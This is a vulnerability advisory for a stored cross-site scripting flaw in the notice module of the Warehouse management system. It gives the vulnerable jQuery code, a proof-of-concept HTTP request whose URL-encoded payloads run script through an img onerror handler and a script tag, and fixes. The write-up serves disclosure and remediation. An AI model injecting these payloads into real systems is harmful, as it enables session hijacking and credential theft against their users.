# Warehouse — Stored XSS in Notice Module (WH-VULN-006)

| Field | Value |
|-------|-------|
| **Vendor** | yeqifu |
| **Product** | Warehouse 仓库管理系统 |
| **Version** | 0.0.1-SNAPSHOT |
| **Type** | Stored Cross-Site Scripting |
| **CWE** | CWE-79 |
| **Authentication** | Low — any authenticated user (via WH-VULN-001) |

## Summary

Notice `title` and `content` are stored without server-side sanitization and rendered via jQuery `.html()` in the notice manager and desktop/workbench pages, executing attacker-controlled HTML/JavaScript in victims' browsers.

## Vulnerable code

**Files:**
- `templates/system/notice/noticeManager.html:280-283`
- `templates/system/index/deskManager.html:120-121,167-170`

```javascript
$("#notice_content").html(data.content);
$("#view_content").html(news.data.content);
hotNewsHtml += '...'+data.data[i].title+'...';  // title injection in list
```

## Proof of Concept

```http
POST /notice/addNotice HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=VALID_SESSION
Content-Length: 95
Connection: close

title=%3Cimg%20src%3Dx%20onerror%3Dalert(document.cookie)%3E&content=%3Cscript%3Ealert(1)%3C%2Fscript%3E
```

**Trigger:** Victim opens workbench (`/sys/toDeskManager`) and double-clicks the poisoned notice row.

## Impact

Session hijacking, credential theft, arbitrary actions as victim user.

## Remediation

Use `.text()` for output or DOMPurify; server-side HTML encoding on save; Content-Security-Policy.

## References

- `POC_VERIFICATION_REPORT.md` §6
